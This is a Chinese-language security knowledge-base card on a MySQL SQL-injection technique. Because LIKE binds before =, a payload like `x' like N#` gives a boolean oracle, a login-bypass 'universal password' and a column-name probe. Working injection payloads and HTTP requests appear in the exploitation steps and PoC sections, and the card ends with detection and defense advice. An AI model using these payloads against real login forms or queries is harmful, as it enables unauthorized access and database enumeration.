---
id: web-generic-sqli-mysql-like-precedence-boolean-universal-column-oracle
title: MySQL LIKE 先于 = 结合：`x' like N#` 布尔判定、`like 列名` 探测列存在与字符串列万能密码
type: scenario
domain: web
path: web/generic/sqli
technique: mysql-like-precedence-boolean-universal-column-oracle
tags:
- web
- sqli
- mysql
- operator-precedence
- boolean-oracle
- universal-password
- column-enumeration
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-21'
updated: '2026-11-21'
verification:
  verified_by: verifier-V994
  verified_at: '2026-11-21T18:06:52+08:00'
  notes: 已对照原文与 14 张图核对：LIKE 先于 = 结合（id=2 like 2 返回 id=1）、int 列 1/0 布尔判定、id=1 like 1 与 like 2 对比、字符串列 username=0 恒真万能密码（xx like 0/2/c 与 +0#）、like 列名 oracle（like user 报 Unknown column、like username 登录成功）、sqli-labs Less-1 检测 payload 均一致；卡内无 sources/URL/作者/文章 ID；原文未标注产品版本，affected_versions 未设置，处理正确；dedup 与 division-null / implicit-cast / like-prefix 等卡机制不同非同链，dup-scan 无涉及 pair；未实际复现。
url: /docs/web/generic/sqli/web-generic-sqli-mysql-like-precedence-boolean-universal-column-oracle/
draft: false
kb_aliases:
- like 优先级高于等号
- id=1' like 1#
- 新型万能密码
- like 列名判断列是否存在
- LIKE 布尔 oracle
- like 0# 万能密码
---

## 一句话结论

MySQL 中 `LIKE` 先于 `=` 结合，`col = expr LIKE pattern` 实际按 `col = (expr LIKE pattern)` 求值，而 `expr LIKE pattern` 只返回 1/0：因此在注入点 `id=1' like 1#` 与 `id=1' like 0#` 可构成不依赖 and/or/空格的布尔 oracle；当被比较列是非数字开头的字符串时，`col=0` 会因隐式转换匹配所有非数字串，`xx' like 0#`、`xx' like 2#`、`xx' like 'c'#` 即成为万能密码；把 LIKE 右侧换成列名 `xx' like username#`，列存在时退化为万能密码、不存在时抛 Unknown column，可用来判断/枚举列名。

## 原理

- **结合顺序**：文章在 MySQL 中用 `select * from admin where id=2 like 2;` 实测返回 id=1 的行——若按 `(id=2) like 2` 解析应返回空，只有按 `id=(2 like 2)` 解析才会得到 `id=1`。同理 `id=3 like 3` 返回 id=1、`id=1 like 2` 为空，说明右侧整体先算。`1 like 1` 为 1，`1 like 2`/`1 like 'x'` 为 0，于是 `col = <字面量> like <模式>` 等价于 `col = (0 或 1)`。
- **int 列布尔判定**：`id=1 like 1` → `id=1` 正常返回；`id=1 like 2` → `id=0` 为空。注入点处 `id=1' like 1#` 返回正常行、`id=1' like 2#` 返回空，即可作为布尔 oracle（sqli-labs Less-1 实测 `?id=1' like 1%23` 正常、`?id=1' like 2%23` 空），payload 中不需要 `and`/`or`/空格。
- **字符串列万能密码**：MySQL 字符串与数字比较时非数字开头的字符串被转成 0。`username='xx' like 0#'` 解析为 `username = ('xx' like 0)` → `'xx' like '0'` 为 0 → `username=0` 对 admin、test 等非数字用户名全部成立；由于 `#` 注释掉后续 password 条件，登录查询取第一行即“登录成功”。`like 1`/`like 2`/`like 'c'` 同样为 false（模式与 `'xx'` 不匹配），效果相同。
- **列名 oracle**：把 pattern 换成标识符，`username='xx' like username#'` → `username = ('xx' like username)`；列存在时比较结果为 0 → `username=0` → 返回全表/登录成功；列不存在时数据库报 `Unknown column 'user' in 'where clause'`，页面报错/登录失败。两者响应可区分，即可逐个猜测列名（原文用 `like user#` 得到未知列错误、`like username#` 成功登录验证）。
- **为何危害是登录绕过/注入探测**：该原语不引入新的权限，但在存在拼接 SQL 的登录或查询处，直接绕过口令校验或完成注入点存在性判断；且 payload 形态简单（引号 + like + 数字/列名 + `#`），可绕过只拦 `and|or|空格|=` 的黑名单。

## 触发条件

- 后端为 MySQL/MariaDB，用户输入被拼接进 SQL（登录或查询参数）。
- 注入内容位于单引号内（`col='$x'`）或数字上下文（`col=$x`）；`#` 或 `-- ` 可注释后续语句。
- 万能密码要求被比较列是非数字开头的字符串列；列名 oracle 要求 SQL 报错可见或错误/成功响应可区分。
- 原文环境未涉及 WAF；该技巧同样可用于绕过过滤 `and/or/空格/=` 的场景。

## 利用步骤

1. 探测结合行为：提交 `id=1 like 1` 与 `id=1 like 2`，前者有结果、后者为空，确认按 `id=(1 like N)` 求值。
2. 注入点布尔判定：`id=1' like 1#`（正常）与 `id=1' like 2#`（空）对比；必要时用 `-- ` 或 `%23` 代替 `#`。
3. 万能密码：在登录框用户名填 `xx' like 0#`（或 `xx' like 2#`、`xx' like 'c'#`），密码任意，提交后若返回首行用户信息/登录成功即绕过。
4. 列名探测：用户名填 `xx' like <候选列名>#`；返回成功说明列存在，报 Unknown column 说明不存在，按常见字典（user、username、passwd、password、email…）枚举。
5. 横向：把 LIKE 结果 1/0 用于逐条件判断，构造布尔盲注（如 `id=1' like 1#` 与条件组合时需重新设计闭合，注意本原语返回的是常量 0/1 而非任意表达式）。

## PoC

```sql
-- 结合顺序验证（文章 MySQL 实测）
select * from admin where id=1 like 1;   -- 返回 id=1
select * from admin where id=1 like 2;   -- 空
select * from admin where id=2 like 2;   -- 返回 id=1（按 id=(2 like 2) 解析）
select * from admin where id=3 like 3;   -- 返回 id=1
select * from admin where name=1 like 2; -- 等价 name=(1 like 2) → name=0 → 非数字 name 全部命中

-- 字符串列隐式转换（万能密码基础）
select * from admin where name=0;        -- 非数字 name 全部命中
```

```http
# 注入点布尔判定（sqli-labs Less-1）
GET /sqli/Less-1/?id=1' like 1%23 HTTP/1.1
Host: target
# 正常回显

GET /sqli/Less-1/?id=1' like 2%23 HTTP/1.1
Host: target
# 空回显

# 万能密码（登录框 username 字段）
POST /login HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded

username=xx' like 0#&password=123456
# 或 username=xx' like 2# / xx' like 'c'#

# 列名探测：成功=列存在，Unknown column=不存在
username=xx' like username#&password=123456
username=xx' like user#&password=123456
```

## 变体与关联

- 变体：`and 1 like 1` 作为注入检测 payload；`LIKE` 可换 `REGEXP` 等同样返回 0/1 的比较运算。
- 变体：字符串列前缀为数字时（如 `1abc`）隐式转换截断为 1，`col=0` 不再匹配全表，万能密码失效。
- 关联：[[web-generic-sqli-mysql-false-injection-implicit-cast-constant-true]]（同用字符串→0 隐式转换做恒真/万能密码，其 payload 列表含 `'like 1#` 但未解释 LIKE 结合顺序与列名 oracle）、[[web-generic-sqli-true-and-like-prefix-blind-no-digits]]（LIKE 前缀盲注，机制不同）、[[web-generic-sqli-login-username-comment-universal-password]]（注释截断登录条件）。

## 检测与防御

- 全部 SQL 使用参数化查询/预编译，禁止把输入拼接进 WHERE；登录查询对返回行数与用户唯一性做校验。
- 关闭数据库错误回显，统一错误页，避免 Unknown column 成为列名 oracle。
- WAF/输入校验关注 `like` 关键字与非常规比较表达式；对登录接口做失败次数限制与告警。
- 检测：登录请求中出现 `like`/`#`/`-- ` 等片段；单账号短时间大量失败；同一 IP 变换列名候选的登录尝试。
